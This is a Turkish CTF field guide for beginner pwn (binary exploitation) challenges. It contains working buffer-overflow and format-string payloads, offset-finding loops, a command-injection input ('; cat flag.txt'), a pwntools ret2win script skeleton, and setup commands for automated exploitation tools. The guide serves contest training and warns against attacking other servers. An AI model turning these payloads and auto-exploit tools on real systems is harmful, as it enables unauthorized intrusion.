# Pwn — CTF El Rehberi

Sana bir program ve genellikle bir `nc adres port` verilir. Program sunucuda çalışır; onu beklemediği bir girdiyle şaşırtıp flag'i yazdırman gerekir. Flag sunucudadır, önce kendi bilgisayarındaki kopyada denersin.

> Programı sanal makinede çalıştır. Örnek dosya adı `challenge`.

Pwn en zor kategorilerden biridir. Bu rehber **kolay soruları** ve doğru başlangıcı anlatır. 20 dakikada ilerleyemezsen başka soruya geç.

## Elinde ne var?

| Elindeki | Yap |
|---|---|
| Program ve `nc adres port` | Aşağıdaki ilk 2 dakika |
| Program, `.c` kodu ve `nc adres port` | **Önce kodu oku**, açık çoğu zaman orada görünür → [3](#3-ghidrada-tehlikeli-noktayı-bul) tablosu |
| Yalnızca `nc adres port` | [1](#1-bağlan-ve-oyna). Matematik sorusu soruyorsa [Misc rehberi](Misc.md#7-nc-ile-bağlanılan-sorular) |
| Yalnızca program, `nc` yok | Bu pwn değildir → [Reverse rehberi](Reverse.md) |
| Program ve `libc.so.6` | ret2libc sorusudur → [6](#6-daha-ileri-sorular) |

### Her soruda: ilk 2 dakika

- [ ] **Bağlan, normal kullan.** Ne sorduğunu not et → [1](#1-bağlan-ve-oyna)
- [ ] **Garip değerler yaz:** `-1`, `0`, `99999999999`
- [ ] **Pwn karnesini çıkar:** `reverselens quick challenge yarismaformati` → [2](#2-programa-bak)

### Ne görüyorsun?

| Gördüğün | Anlamı | Git |
|---|---|---|
| 200 tane `A` yazınca `Segmentation fault` | Taşma var | [4.1](#41-taşma-buffer-overflow) |
| `*** stack smashing detected ***` | Taşma var ama koruma da var | [6](#6-daha-ileri-sorular), `Canary` satırı |
| `%p` yazınca `0x7ffc...` gibi bir şey çıktı | Format string | [4.2](#42-format-string) |
| Karnede `ÇAĞRILMAYAN FONKSİYON` yazıyor | ret2win | [7](#7-ret2win-çağrılmayan-fonksiyona-gitmek) |
| Karnede "değişken var, ... ile karşılaştırılıyor" | O değişkenin üzerine yaz | [4.1](#41-taşma-buffer-overflow) |
| Eksi sayı yazınca paran arttı | Sayı hatası, flag'i satın al | [1](#1-bağlan-ve-oyna) |
| Menüde "ekle, sil, düzenle, göster" | Heap sorusu, zordur | [6](#6-daha-ileri-sorular) |
| Parola soruyor | Program içinde yazıyor olabilir | [Reverse rehberi](Reverse.md) |
| Kendi bilgisayarımda oldu | | [5. Sunucuya gönder](#5-sunucuya-gönder) |

## Yarışmadan önce kur

```bash
sudo apt install checksec gdb python3-pwntools
```

## 1. Bağlan ve oyna

```bash
nc adres port
```

Menü varsa her seçeneği dene. Ne sorduğunu not et: isim mi, sayı mı, parola mı?

**Kod bilmeden çözülenler:** Önce bunları yaz.

| Program ne istiyor? | Dene |
|---|---|
| Miktar, fiyat, sayı | `-1`, `0`, `-100` |
| Büyük sayı | `2147483647`, `2147483648`, `4294967295` |
| Menü seçimi | Listede olmayan numara: `0`, `99`, `-1` |
| İsim veya metin | Çok uzun metin (100 tane `A`) |
| Parola | `strings` ile bulduğun kelimeler |

Örnek: Mağazada `-10` ürün alınca paran artıyorsa çözüm budur.

## 2. Programa bak

### Kısa yol: pwn karnesi

[ReverseLens](MyCtfTools/ReverseLens/README.md) programı çalıştırmadan okur, sunucuya bağlanmaz:

```bash
reverselens quick challenge yarismaformati
```

Ekrandaki `PWN KARNESİ` bölümüne bak. `.c` dosyası verildiyse onu da aynı komutla araca ver.

| Karnede yazan | Ne işine yarar? |
|---|---|
| `Korumalar` | Hangi yolun kapalı olduğunu söyler |
| `TAŞMA` | Hangi fonksiyon kutudan fazlasını okuyor |
| `Kutunun başından dönüş adresine: 40 bayt` | Kaç harften sonra dönüş adresine gelirsin |
| `Kutudan 44 bayt sonra bir değişken var, 0x... ile karşılaştırılıyor` | Hangi değişkeni neye çevirmelisin ([4.1](#41-taşma-buffer-overflow)) |
| `FORMAT STRING` | [4.2](#42-format-string) |
| `ÇAĞRILMAYAN FONKSİYON` | Gitmen gereken yer ve adresi ([7](#7-ret2win-çağrılmayan-fonksiyona-gitmek)) |
| `SORU TÜRÜ` ve `REHBER` | Bu rehberde okuyacağın bölüm |

Karne çözümü yazmaz, sana neyi kullanacağını söyler. Klasik bir soruysa [hazır otomatik araçları](#8-hazır-otomatik-araçlar) da deneyebilirsin. Araç yoksa aynı bilgileri elle topla:

### Elle

```bash
file challenge
strings challenge | grep -iE 'yarismaformati{|flag{'
strings challenge | grep -iE 'flag|pass|/bin/sh|system'
checksec --file=challenge
chmod +x challenge
./challenge
```

> **⚠️ `yarismaformati` yazan yere girdiğin yarışmanın flag formatını yaz.** Her yarışmada değişir. Örneğin `stmctf{`, `bayraksende{`, `mebrobot{`. Doğru format yarışmanın kurallar sayfasında yazar. Değiştirmezsen flag dosyada olsa bile göremezsin.

Yerelde denemek için sahte flag koy: `echo 'flag{deneme}' > flag.txt`

**checksec ne diyor?**

| Satır | Kolay anlamı |
|---|---|
| `No canary found` | Taşma fark edilmez, taşma sorusu olabilir |
| `Canary found` | Taşma zor, başka bir açık ara |
| `No PIE` | Fonksiyon adresleri hep aynı, işin kolay |
| `PIE enabled` | Adresler her çalışmada değişir |
| `NX disabled` | Eski usul, daha kolay soru |

## 3. Ghidra'da tehlikeli noktayı bul

Programı Ghidra ile aç ([nasıl?](Reverse.md#6-ghidra-windows-ve-linux)) ve `main` fonksiyonunu oku.

| Kodda gördüğün | Anlamı | Ne yapmalı? |
|---|---|---|
| `gets(isim)` | Sınırsız okuyor | Taşma → [4.1](#41-taşma-buffer-overflow) |
| `scanf("%s", isim)` | Sınırsız okuyor | Taşma → [4.1](#41-taşma-buffer-overflow) |
| `char isim[32]` ama `read(0, isim, 200)` | Kutudan fazla okuyor | Taşma → [4.1](#41-taşma-buffer-overflow) |
| `printf(isim)` (tırnaksız) | Yazdığın şey komut sayılır | Format string → [4.2](#42-format-string) |
| `if (yetki != 0)` ve `yetki` hiç değişmiyor | Üzerine yazman isteniyor | Taşma → [4.1](#41-taşma-buffer-overflow) |
| Hiç çağrılmayan `win`, `flag`, `shell` fonksiyonu | Oraya atlaman isteniyor | "ret2win" sorusu → [7](#7-ret2win-çağrılmayan-fonksiyona-gitmek) |
| `strcmp(girdi, "...")` | Parola düz yazı | Parolayı gir |
| `rand()` ve `srand(time(0))` | Sayı tahmin edilebilir | Google: `srand time ctf` |
| `system(...)` içinde senin yazdığın | Komut ekle | `; cat flag.txt` |

## 4. Belirtiyi dene

### 4.1. Taşma (Buffer Overflow)

Program 32 harflik yer ayırmış, sen 100 harf yazarsan fazlası yandaki bilgilerin üzerine yazılır.

```bash
python3 -c "print('A'*100)" | ./challenge
```

| Ne oldu? | Anlamı |
|---|---|
| `Segmentation fault` | Taşma var |
| Flag geldi veya "yetkin var" dedi | Yandaki değeri değiştirdin, bitti |
| `stack smashing detected` | Koruma (canary) var |
| Hiçbir şey | Sayıyı artır: `200`, `500` |

**Yalnızca bir değişkeni değiştirmek yetiyorsa** uzunluğu birer birer dene:

```bash
for i in $(seq 1 200); do
  python3 -c "print('A'*$i)" | ./challenge 2>/dev/null | grep -qiE 'yarismaformati{|flag{' && echo "Uzunluk: $i" && break
done
```

**Değişkenin belli bir sayı olması gerekiyorsa** (`if (key == 0x41424344)`): Bilgisayar sayıları bellekte **sondan başa** tutar. `0x41424344` için `\x44\x43\x42\x41` yazılır. Önce değişkene kadar olan boşluğu doldur, sonra sayıyı koy. `32` yerine kendi uzaklığını yaz:

```bash
python3 -c "import sys; sys.stdout.buffer.write(b'A'*32 + b'\x44\x43\x42\x41')" | ./challenge
```

### 4.2. Format String

İsim sorulan yere şunu yaz:

```text
%p.%p.%p.%p.%p.%p
```

Ekranda `0x7ffd...` gibi sayılar görürsen açık vardır. Flag bellekteyse yazı olarak okumayı dene:

```bash
for i in $(seq 1 40); do echo "%$i\$s" | ./challenge 2>/dev/null | grep -aiE 'yarismaformati{|flag{'; done
```

Bir sonuç gelmezse aynı şeyi `%$i\$p` ile yap, çıkan hex sayıları CyberChef'te `From Hex` ile çöz. Harfler ters sırada çıkar (`{galf`), 8'li parçaları kendi içinde ters çevir.

### 4.3. Dönüş adresine kaç bayt var?

Karne bunu yazar. Emin olmak için veya karne bulamadıysa `gdb` ile ölç. `cyclic`, her 4 harfi farklı olan bir yazı üretir; çökme anında gördüğün harflerden uzaklık hesaplanır.

```bash
pwn cyclic 200 > girdi.txt
gdb ./challenge
```

`gdb` içinde sırayla:

```text
run < girdi.txt
x/wx $rsp
```

Program 32 bitse ikinci satır yerine `p/x $eip` yaz. Çıkan sayıyı (`0x6161616b` gibi) `gdb`'den çıkıp (`quit`) sor:

```bash
pwn cyclic -l 0x6161616b
```

Çıkan sayı uzaklıktır.

## 5. Sunucuya gönder

Yerelde işe yarayan girdiyi aynen gönder:

```bash
python3 -c "print('A'*44)" | nc adres port
```

Sunucu hemen kapanıyorsa bağlantıyı açık tut:

```bash
(python3 -c "print('A'*44)"; cat) | nc adres port
```

`44` yerine kendi bulduğun sayıyı yaz. Bağlantı açık kaldıysa `ls` ve `cat flag.txt` yaz.

## 6. Daha ileri sorular

Aşağıdaki türler için `pwntools` ile kısa bir betik gerekir. Son sütunda, çözümü adım adım okuyabileceğin örnek var:

| Belirti | Tür | Google'a yaz | Örnek |
|---|---|---|---|
| Çağrılmayan `win` fonksiyonu var | ret2win | `ret2win pwntools example` | [Bölüm 7](#7-ret2win-çağrılmayan-fonksiyona-gitmek) |
| `win` yok, `NX disabled` | shellcode | `ret2shellcode ctf` | [05](https://github.com/cihangungor/CTF/tree/main/pwn/binary_exploitation_101/05-injecting_custom_shellcode) |
| `win` yok, `NX enabled` | ret2libc, ROP | `ret2libc 64 bit ctf` | [06](https://github.com/cihangungor/CTF/tree/main/pwn/binary_exploitation_101/06-return_to_libc), [ROP Emporium](https://ropemporium.com/) |
| `PIE enabled` ve format string | önce adres sızdırma | `leak pie format string ctf` | [08](https://github.com/cihangungor/CTF/tree/main/pwn/binary_exploitation_101/08-leak_pie_ret2libc) |
| Format string, `Partial RELRO` | GOT değiştirme | `got overwrite format string` | [09](https://github.com/cihangungor/CTF/tree/main/pwn/binary_exploitation_101/09-overwriting_got) |
| `Canary found` ve format string | canary okuma | `bypass canary format string` | [10](https://github.com/cihangungor/CTF/tree/main/pwn/binary_exploitation_101/10-bypassing_canaries) |
| Program adres ve boy soruyor, oraya yazıyor veya oradan okuyor | istediğin adresi okuma / yazma | `arbitrary read write ctf` | [pwn.college](https://pwn.college/) |
| `malloc`, `free` ve menü var | heap | `heap ctf use after free` | [how2heap](https://github.com/shellphish/how2heap) |

Bu örnekleri **yarışmadan önce** bilgisayarına indir: `git clone https://github.com/cihangungor/CTF`

**Çalışmak için (yarışmadan önce):**

- [pwn.college](https://pwn.college/): sıfırdan, adım adım
- [ir0nstone notları](https://ir0nstone.gitbook.io/notes): kısa anlatım ve örnek betikler
- [picoCTF](https://picoctf.org/): kolay Pwn soruları

Kendi çözdüğün soruların betiklerini bir klasörde sakla. Yarışmada benzeri çıkarsa yalnızca sayıları değiştirirsin.

## 7. ret2win: çağrılmayan fonksiyona gitmek

Programda flag'i yazdıran bir fonksiyon var ama kimse onu çağırmıyor. En kolay betikli pwn sorusudur, mantığını bir kez anlarsan diğerleri de açılır.

**Ne oluyor?** Bir fonksiyon bitince program "nereye dönecektim?" diye yığındaki **dönüş adresine** bakar. Taşma varsa o adresin üzerine sen yazarsın.

```text
[ kutu ............... ][ kayıtlı rbp ][ dönüş adresi ]
  AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA  gitmek istediğin yer
```

**Üç bilgi lazım:**

| Bilgi | Karnedeki satır | Elle |
|---|---|---|
| Dönüş adresine uzaklık | `Kutunun başından dönüş adresine` | [4.3](#43-dönüş-adresine-kaç-bayt-var) |
| Fonksiyonun adresi | `ÇAĞRILMAYAN FONKSİYON` | `nm challenge \| grep -i win` |
| 32 bit mi, 64 bit mi? | İlk satır | `file challenge` |

**Betiğin iskeleti.** `BURAYA_...` yazan yerleri sen dolduracaksın. `coz.py` adıyla kaydet:

```python
from pwn import *

context.binary = "./challenge"        # 32 bit mi 64 bit mi, buradan anlar

s = process("./challenge")            # önce kendi bilgisayarında
# s = remote("BURAYA_ADRES", BURAYA_PORT)   # çalışınca üstteki satırı sil, bunu aç

print(s.recv())                       # programın sorusunu oku

doldur = b"A" * BURAYA_UZAKLIK        # dönüş adresine kadar boşluk
hedef = pack(BURAYA_FONKSIYON_ADRESI) # sayıyı belleğin istediği sıraya çevirir

s.sendline(doldur + hedef)
s.interactive()                       # cevabı ekranda göster
```

```bash
python3 coz.py
```

**Neden `pack`?** Adres `0x401196` ise belleğe `96 11 40 00...` sırasıyla yazılmalı. Elle ters çevirmek yerine `pack` yapar.

**Olmadıysa:**

| Ne oldu? | Neden? |
|---|---|
| Program normal bitti | Uzaklık kısa kaldı. [4.3](#43-dönüş-adresine-kaç-bayt-var) ile ölç |
| `Segmentation fault`, fonksiyonun yazısı hiç çıkmadı | Uzaklık veya adres yanlış |
| 64 bitte fonksiyonun yazısı çıktı, `system` satırında çöktü | Yığın hizası. Google: `ret2win stack alignment movaps` |
| `stack smashing detected` | Canary var, bu yol kapalı. [6](#6-daha-ileri-sorular) |
| Yerelde oldu, sunucuda olmadı | Yanlış satır açık kaldı veya program önce başka bir soru soruyor. `nc` ile bağlanıp sırasına bak |
| `PIE enabled` | Fonksiyonun adresi her seferinde değişir, önce adres sızdırmak gerekir. [6](#6-daha-ileri-sorular) |

**Fonksiyon bilgi istiyorsa** (karnede `1. bilgi (parametre) 0x... olmalı` yazar): 32 bitte bilgiler yığından, 64 bitte `rdi` ve `rsi` adlı kutulardan okunur. Bu yüzden 64 bitte küçük kod parçaları (gadget) gerekir. Örnek: [04](https://github.com/cihangungor/CTF/tree/main/pwn/binary_exploitation_101/04-ret2win_with_params)

## 8. Hazır otomatik araçlar

Başkalarının yazdığı bu araçlar kolay ve klasik pwn sorularını kendileri çözmeyi dener. Önce [pwn karnesini](#kısa-yol-pwn-karnesi) çıkar, çünkü aracın işe yarayıp yaramayacağını karne söyler:

| Karnedeki `SORU TÜRÜ` | Otomatik araç dener mi? |
|---|---|
| ret2win, ret2libc, shellcode | Evet, en çok burada işe yarar |
| Format string | Evet, ama daha sık takılır |
| Değişkenin üzerine yazma | Çoğu zaman hayır. Elle daha kolay → [4.1](#41-taşma-buffer-overflow) |
| Heap, menülü program, adres okuma / yazma | Hayır → [6](#6-daha-ileri-sorular) |

### Hangisini seçmeliyim?

| Sıra | Araç | Neden? |
|---|---|---|
| **1** | [PwnPasi](#pwnpasi) | Kali için hazırlanmış, tek komutla çalışır. Taşma ve format string sorularını dener. Önce bunu kur |
| 2 | [BinSmasher](#binsmasher) | En güncel ve en çok yöntem deneyen. Kurulumu ve seçenekleri daha karışık |
| 3 | [autorop](#autorop) | Yalnızca klasik taşma (ret2libc) soruları. 2022'den beri güncellenmedi |
| 4 | [Zeratool](#zeratool) | Taşma ve format string. 2023'ten beri güncellenmedi, eski Ubuntu sürümlerinde denenmiş |
| Yardımcı | [one_gadget](#one_gadget-yardımcı) | Soruyu çözmez. `libc.so.6` verilen sorularda gidilecek hazır adresi bulur |
| Yardımcı | [pwninit](https://github.com/io12/pwninit) | Soruyu çözmez. Yanında `libc.so.6` verilen programı kendi bilgisayarında çalışır hâle getirir |

Hepsini kurman gerekmez. **Yarışmadan önce** sanal makinede birini kur, kolay bir soruda dene.

> **⚠️ Yalnızca sorunun verdiği adreste kullan.** Yarışma sitesinde, başka takımlarda veya başka bir sunucuda denemek suçtur. Bazı yarışmalar otomatik araçları yasaklar, önce kuralları oku.

Komutlarda `challenge` yerine programın adını, `ADRES` ve `PORT` yerine sorudaki `nc` satırında yazanları koy. Bağlantı açık kaldıysa `ls` ve `cat flag.txt` yaz.

### PwnPasi

Kaynak: [github.com/heimao-box/pwnpasi](https://github.com/heimao-box/pwnpasi)

**Kur:**

```bash
git clone https://github.com/heimao-box/pwnpasi.git
cd pwnpasi
python3 setup.py
```

**Kullan** (önce kendi bilgisayarında, sonra sunucuda):

```bash
python3 pwnpasi.py -l ./challenge
python3 pwnpasi.py -l ./challenge -ip ADRES -p PORT
```

| Durum | Sona ekle |
|---|---|
| Soruda `libc.so.6` verildi | `-libc ./libc.so.6` |
| Uzaklığı yanlış buluyor | `-f 40` (karnedeki `dönüş adresine` sayısı) |
| Ne yaptığını görmek istiyorsun | `-v` |

### BinSmasher

Kaynak: [github.com/VABISMO/binsmasher](https://github.com/VABISMO/binsmasher)

**Kur:**

```bash
sudo apt install -y python3-venv gdb radare2 socat binutils file patchelf checksec
git clone https://github.com/VABISMO/binsmasher
cd binsmasher
python3 -m venv ortam
source ortam/bin/activate
pip install pwntools rich boofuzz frida-tools ropper
pip install -e .
```

**Kullan** (sunucuda):

```bash
binsmasher binary -b ./challenge --host ADRES --port PORT --detect-vuln --adaptive-timeout -t
```

**Kendi bilgisayarında denemek için** programı önce bir kapıya bağla. Bir terminalde:

```bash
socat TCP-LISTEN:1337,reuseaddr,fork EXEC:./challenge
```

Diğer terminalde:

```bash
binsmasher binary -b ./challenge --host 127.0.0.1 --port 1337 --detect-vuln -t
```

| Seçenek | Ne yapar? |
|---|---|
| `--detect-vuln` | Açığın türünü kendisi bulur |
| `-t` | Bulduğu yolu dener |
| `--template` | Çözüm betiğini dosyaya yazar. Aç, oku, öğren |
| `--interactive` | Başarırsa bağlantıyı açık bırakır |

> Bu aracın pwn sorusu dışında işler için bölümleri de var. Yarışmada sana yalnızca `binary` bölümü lazım, diğerlerini kullanma.

### autorop

Kaynak: [github.com/mariuszskon/autorop](https://github.com/mariuszskon/autorop)

**Kur:**

```bash
sudo apt install -y python3-venv
git clone https://github.com/mariuszskon/autorop
cd autorop
python3 -m venv ortam
source ortam/bin/activate
pip install .
```

**Kullan:** Araç, programın çökme kaydını okur. Bilgisayarı her açtığında önce şunu bir kez yaz:

```bash
sudo sysctl -w kernel.core_pattern=core.%p
ulimit -c unlimited
```

Sonra:

```bash
autorop ./challenge
autorop ./challenge ADRES PORT
```

### Zeratool

Kaynak: [github.com/ChrisTheCoolHut/Zeratool](https://github.com/ChrisTheCoolHut/Zeratool)

**Kur:**

```bash
sudo apt install -y python3-venv radare2
python3 -m venv zeratool
source zeratool/bin/activate
pip install zeratool
```

**Kullan:**

```bash
zerapwn.py ./challenge
zerapwn.py ./challenge -u ADRES -p PORT
```

| Durum | Sona ekle |
|---|---|
| Soruda `libc.so.6` verildi | `-l ./libc.so.6` |
| Yalnızca taşma arasın | `--overflow_only` |
| Yalnızca format string arasın | `--format_only` |

### one_gadget (yardımcı)

Kaynak: [github.com/david942j/one_gadget](https://github.com/david942j/one_gadget)

Bazı `libc.so.6` dosyalarının içinde, **tek başına komut satırı açan** küçük kod parçaları vardır. Bu araç onların yerini söyler. Soruda `libc.so.6` verildiyse ve çözüm betiğini kendin yazıyorsan işini kısaltır.

**Kur:**

```bash
sudo apt install -y ruby
sudo gem install one_gadget
```

**Kullan** (programı değil, sorudaki libc dosyasını ver):

```bash
one_gadget ./libc.so.6
```

| Çıktıda | Anlamı |
|---|---|
| `0x...` ile başlayan satır | Parçanın libc içindeki yeri. Gerçek adres = libc'nin bellekteki başlangıcı + bu sayı |
| `constraints` | Çalışması için gereken koşullar. Koşulu en az olandan başla, olmazsa sıradakini dene |

Libc'nin başlangıcı her çalışmada değişir, önce programdan bir adres sızdırman gerekir → [6](#6-daha-ileri-sorular), `ret2libc` satırı. Hiçbiri olmazsa `one_gadget -l 1 ./libc.so.6` daha fazlasını gösterir.

### Takılırsan

| Sorun | Yap |
|---|---|
| `externally-managed-environment` hatası | Araç klasöründe `python3 -m venv ortam` ve `source ortam/bin/activate` yaz, kurulumu tekrarla |
| `command not found` (ertesi gün) | Aracın klasörüne gir, `source ortam/bin/activate` yaz. Zeratool için: `source zeratool/bin/activate` |
| `Permission denied` | `chmod +x ./challenge` |
| Kurulum bir türlü olmuyor | Uğraşma, sıradaki aracı dene |
| Kendi bilgisayarında oldu, sunucuda olmadı | Sunucunun `libc.so.6` dosyası farklıdır. Soruda verildiyse araca onu da ver |

**Araç 5 dakikada çözemediyse** karnedeki `REHBER` bölümüne dön. **Çözdüyse** ne yaptığını [7. bölümle](#7-ret2win-çağrılmayan-fonksiyona-gitmek) karşılaştır: benzer soruda araç takılırsa kendin yapabilirsin.

## Takıldım

- [ ] Karnedeki `REHBER` satırının gösterdiği bölümü okudum.
- [ ] `-1` ve çok büyük sayı denedim.
- [ ] Çok uzun metin denedim.
- [ ] `%p.%p.%p` denedim.
- [ ] `strings` çıktısındaki her kelimeyi parola olarak denedim.
- [ ] Soru aslında [Reverse](Reverse.md) olabilir mi diye baktım.
- [ ] Soruda verilen `.c` dosyasını okudum; açık çoğu zaman orada görünür.

> PİTO EduBounty — CTF El Rehberi. Terminal komutları Kali Linux için hazırlanmıştır.
